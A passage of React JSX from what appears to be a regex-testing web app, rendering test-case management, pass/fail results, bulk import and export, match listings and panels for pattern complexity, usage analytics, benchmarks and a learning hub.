                </button>
              </div>
            </div>

            {/* Sample Test Suites */}
            <div className="sample-suites">
              <h4>Sample Test Suites:</h4>
              <div className="suite-buttons">
                <button onClick={() => loadSampleTestSuite('email')} className="suite-btn">
                  📧 Email Tests
                </button>
                <button onClick={() => loadSampleTestSuite('phone')} className="suite-btn">
                  📞 Phone Tests
                </button>
                <button onClick={() => loadSampleTestSuite('url')} className="suite-btn">
                  🌐 URL Tests
                </button>
              </div>
            </div>

            {/* Test Results Summary */}
            {testResults.total > 0 && (
              <div className={`test-results-summary ${testResults.successRate === 100 ? 'success' : testResults.successRate > 0 ? 'warning' : 'error'}`}>
                <div className="summary-stats">
                  <span>Total: {testResults.total}</span>
                  <span>✅ Passed: {testResults.passed}</span>
                  <span>❌ Failed: {testResults.failed}</span>
                  <span>Success Rate: {testResults.successRate}%</span>
                </div>
                {testResults.successRate === 100 && (
                  <div className="success-message">
                    🎉 All tests passed! Your regex pattern is working perfectly.
                  </div>
                )}
              </div>
            )}

            {/* Bulk Operations */}
            <div className="bulk-import-section">
              <h4>Bulk Operations</h4>
              <textarea
                value={bulkTestInput}
                onChange={(e) => setBulkTestInput(e.target.value)}
                placeholder="Enter one test string per line for bulk operations..."
                className="bulk-import-textarea"
                rows="3"
              />
              <div className="bulk-import-controls">
                <button onClick={importBulkTestCases} className="control-btn primary">
                  📥 Import as Test Cases
                </button>
                <button onClick={quickBatchValidate} className="control-btn success">
                  ⚡ Quick Batch Validate
                </button>
                <button onClick={exportTestCases} className="control-btn secondary">
                  📤 Export Test Cases
                </button>
                <label className="file-upload-btn control-btn secondary">
                  📁 Import from File
                  <input
                    type="file"
                    accept=".json"
                    onChange={importTestCasesFromFile}
                    style={{ display: 'none' }}
                  />
                </label>
              </div>
            </div>

            {/* Test Cases List */}
            <div className="test-cases-list">
              {testCases.length === 0 ? (
                <div className="no-test-cases">
                  <p>No test cases yet. Add some test cases to validate your pattern!</p>
                  <p>💡 Try importing sample test suites or adding your own test cases.</p>
                </div>
              ) : (
                testCases.map((testCase, index) => (
                  <div key={testCase.id} className={`test-case-item ${testCase.passed === true ? 'passed' : testCase.passed === false ? 'failed' : ''}`}>
                    <div className="test-case-content">
                      <div className="test-case-header">
                        <span className="test-case-number">Test #{index + 1}</span>
                        {testCase.executionTime && (
                          <span className="execution-time">
                            {testCase.executionTime.toFixed(2)}ms
                          </span>
                        )}
                      </div>
                      
                      <div className="test-case-inputs">
                        <input
                          type="text"
                          value={testCase.text}
                          onChange={(e) => updateTestCase(testCase.id, 'text', e.target.value)}
                          placeholder="Enter test string..."
                          className="test-case-input"
                        />
                        <select
                          value={testCase.shouldMatch}
                          onChange={(e) => updateTestCase(testCase.id, 'shouldMatch', e.target.value === 'true')}
                          className="test-case-select"
                        >
                          <option value="true">Should Match</option>
                          <option value="false">Should Not Match</option>
                        </select>
                      </div>
                      
                      <div className="test-case-results">
                        {testCase.actualMatch !== null && (
                          <>
                            <span className={`result-indicator ${testCase.passed ? 'passed' : 'failed'}`}>
                              {testCase.passed ? '✅ PASS' : '❌ FAIL'}
                            </span>
                            <span className="result-detail">
                              Expected: {testCase.shouldMatch ? 'Match' : 'No Match'} | 
                              Actual: {testCase.actualMatch ? 'Match' : 'No Match'}
                            </span>
                            {testCase.matches.length > 0 && (
                              <span className="matches-count">
                                Found {testCase.matches.length} match(es)
                              </span>
                            )}
                          </>
                        )}
                        {testCase.error && (
                          <span className="result-error">Error: {testCase.error}</span>
                        )}
                      </div>
                    </div>
                    
                    <div className="test-case-actions">
                      <button 
                        onClick={() => {
                          const result = runSingleTest(testCase);
                          if (result) {
                            updateTestCase(testCase.id, 'actualMatch', result.actualMatch);
                            updateTestCase(testCase.id, 'passed', result.passed);
                            updateTestCase(testCase.id, 'error', result.error);
                            updateTestCase(testCase.id, 'matches', result.matches);
                            updateTestCase(testCase.id, 'executionTime', result.executionTime);
                          }
                        }}
                        className="action-btn test-single"
                        disabled={isTesting}
                      >
                        Test
                      </button>
                      <button 
                        onClick={() => removeTestCase(testCase.id)}
                        className="action-btn remove"
                      >
                        ×
                      </button>
                    </div>
                  </div>
                ))
              )}
            </div>
          </div>

          {/* Existing Results Sections */}
          {error && (
            <div className={`error-section ${error.includes('✅') || error.includes('🎉') ? 'success-message' : ''}`}>
              <h3>{error.includes('✅') || error.includes('🎉') ? '✅ Success:' : '❌ Error:'}</h3>
              <div className="error-message">{error}</div>
            </div>
          )}

          {matches.length > 0 && !livePreview.enabled && (
            <div className="results-section">
              <h3>✅ Quick Test Matches Found ({matches.length}):</h3>
              <div className="matches-list">
                {matches.map((match, index) => (
                  <div key={index} className="match-item">
                    <span className="match-number">#{index + 1}</span>
                    <span className="match-content">{match.match}</span>
                    <span className="match-position">at position {match.index}</span>
                    {match.groups.length > 0 && (
                      <div className="match-groups">
                        Groups: {match.groups.map((group, i) => (
                          <span key={i} className="group">${i + 1}: "{group}"</span>
                        ))}
                      </div>
                    )}
                  </div>
                ))}
              </div>
            </div>
          )}

          {matches.length === 0 && pattern && testText && !error && !livePreview.enabled && (
            <div className="no-matches">
              <h3>❌ No matches found in quick test</h3>
              <p>The pattern did not match any part of the test text.</p>
            </div>
          )}


<div className="explanation-section">
            <h3>📖 Pattern Explanation:</h3>
            <pre className="explanation-text">{explanation}</pre>
          </div>
          
          <PatternComplexityDisplay 
      analysis={complexityAnalysis}
      getComplexityColor={getComplexityColor}
      getRiskColor={getRiskColor}
    />
    <PatternUsageAnalytics 
      analytics={usageAnalytics}
      timeRange={timeRange}
      onTimeRangeChange={setTimeRange}
      onClearAnalytics={() => {
        const clearedAnalytics = clearAnalytics();
        setUsageAnalytics(clearedAnalytics);
      }}
      onExportAnalytics={exportAnalytics}
    />
    
    <PerformanceBenchmark
        benchmark={performanceBenchmark}
        onStartBenchmark={handleStartBenchmark}
        onStopBenchmark={handleStopBenchmark}
        onUpdateConfig={handleUpdateConfig}
        onClearResults={handleClearResults}
        onExportResults={handleExportResults}
    />

     <LearningHubPanel
      isOpen={showLearningPanel}
      onClose={() => setShowLearningPanel(false)}
      challenges={learningChallenges}
      onStartChallenge={(challenge) => {
        setCurrentChallenge(challenge);
        setPattern(challenge.pattern);
        setTestText(challenge.testCases.map(tc => tc.text).join('\n'));
        setShowLearningPanel(false);
      }}
      progress={learningProgress}
    />
          
        </div>
      </div>
    </div>
  );
};

export default RegexGenerator;